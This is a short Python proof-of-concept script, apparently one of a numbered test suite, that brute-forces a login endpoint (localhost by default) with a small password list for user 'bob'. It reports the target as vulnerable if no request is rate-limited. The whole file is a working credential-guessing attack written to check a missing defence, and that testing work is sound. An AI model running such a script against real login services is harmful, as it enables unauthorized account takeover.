"""PoC V07 - Missing Rate Limiting (CWE-307). Brute force the login endpoint."""
import os
import sys

import requests

BASE = os.environ.get("BASE_URL", "http://127.0.0.1:5000")

WORDLIST = ["123456", "password", "qwerty", "admin", "letmein",
            "fleet", "bob2023", "Bob#Secret9"]  # last one is correct


def run(base: str = BASE) -> bool:
    attempts = 0
    throttled = False
    found = None
    for pwd in WORDLIST:
        attempts += 1
        r = requests.post(f"{base}/api/login",
                          json={"username": "bob", "password": pwd}, timeout=5)
        if r.status_code == 429:
            throttled = True
            print(f"[V07] attempt {attempts} '{pwd}' -> 429 THROTTLED")
            break
        if r.status_code == 200:
            found = pwd
            print(f"[V07] attempt {attempts} '{pwd}' -> 200 SUCCESS")
            break
        print(f"[V07] attempt {attempts} '{pwd}' -> 401")
    ok = found is not None and not throttled
    print(f"[V07] RESULT: {'VULNERABLE - brute forced in %d tries' % attempts if ok else 'throttled'}")
    return ok


if __name__ == "__main__":
    sys.exit(0 if run() else 1)
